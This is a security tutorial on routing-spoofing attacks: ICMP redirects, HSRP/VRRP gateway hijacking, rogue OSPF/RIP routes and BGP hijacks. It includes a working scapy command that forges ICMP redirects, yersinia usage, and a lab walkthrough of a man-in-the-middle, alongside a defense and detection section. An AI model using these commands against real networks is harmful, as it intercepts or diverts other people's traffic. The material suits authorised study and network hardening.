# Routing Spoofing (ICMP Redirect / FHRP / OSPF / BGP)

Lying about network paths so traffic flows through you (intercept) or away from its
destination (blackhole) — from a single host up to whole internet prefixes.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · scope ladder · lab setup · host & LAN attacks · BGP (concept)
· walkthrough · detection & defense.

---

## How it works

Routing protocols historically trust their peers. Inject a false route and hosts or
routers send traffic the wrong way — to you, or nowhere.

```text
Scope ladder (smallest -> largest):
  Host     ICMP redirect        "better path to X is via me"
  LAN      FHRP hijack (HSRP/VRRP)  "I am the default gateway"
  LAN/ent  rogue OSPF/RIP        inject routes into the IGP
  Internet BGP hijack           announce a prefix you don't own (or a more-specific /24)
```

## Lab setup

```text
Attacker (Kali)  192.168.56.10
Victim           192.168.56.20
Gateway          192.168.56.1
```

## Host & LAN attacks

**ICMP redirect** — tell a victim a better route runs through you:

```bash
# scapy: tell .20 that the route to 8.8.8.8 is now via attacker .10
sudo python3 -c "from scapy.all import *; \
send(IP(src='192.168.56.1',dst='192.168.56.20')/ICMP(type=5,code=1,gw='192.168.56.10')/\
IP(src='192.168.56.20',dst='8.8.8.8')/UDP())"
sudo sysctl -w net.ipv4.ip_forward=1        # relay so it's a MITM, not a blackhole
```

**FHRP hijack (HSRP/VRRP)** — win the gateway election to *become* the default
gateway (higher priority than the real routers):

```bash
sudo yersinia -G                 # HSRP/VRRP attacks in the GUI
# loki / scapy can craft HSRP "coup" packets with priority 255
```

**Rogue OSPF/RIP** — inject routes into an unauthenticated IGP (loki, scapy,
`ettercap` plugins). Authentication on the protocol shuts this down.

## BGP hijack (internet scope — concept)

Announcing a prefix you don't own (or a longer, more-specific one so it wins
longest-prefix-match) pulls global traffic toward your AS — used for interception
and for crypto-heist route hijacks. This is ISP/lab-scope (you need a BGP speaker
and a peering/lab like GNS3/containerlab). The defensive knowledge is the point.

## Walkthrough — ICMP-redirect MITM on the LAN

```bash
# 1. confirm the victim HONORS redirects (many modern OS ignore them by default)
victim$ sysctl net.ipv4.conf.all.accept_redirects      # = 1 means vulnerable
# 2. send the redirect + forward
attacker$ sudo sysctl -w net.ipv4.ip_forward=1
attacker$ sudo python3 redirect.py                      # the scapy one-liner above, in a loop
# 3. victim installs a host route via you
victim$ ip route get 8.8.8.8
8.8.8.8 via 192.168.56.10 dev eth0                       # <- through you
```

If the victim ignores ICMP redirects (modern default), this no-ops — which is
exactly the defense.

## Detection & defense (blue team)

```text
ICMP redirects   net.ipv4.conf.all.accept_redirects=0 ; secure_redirects=0 (host hardening)
FHRP             authentication on HSRP/VRRP; control-plane policing
OSPF/RIP         protocol authentication; passive-interface on access ports
BGP              RPKI ROAs + origin validation; strict prefix filters; max-prefix; IRR; peer-lock
Monitor          BGPStream / RIPE RIS / Cloudflare Radar for hijacks of your prefixes; unexpected route changes
```

> LAN MITM primitives that don't touch routing → **ARP Spoofing** / **DHCP
> Spoofing**. Source-address forgery → **IP Spoofing**.

---

<div align="center">

**Author / Gresa Hisa**

</div>
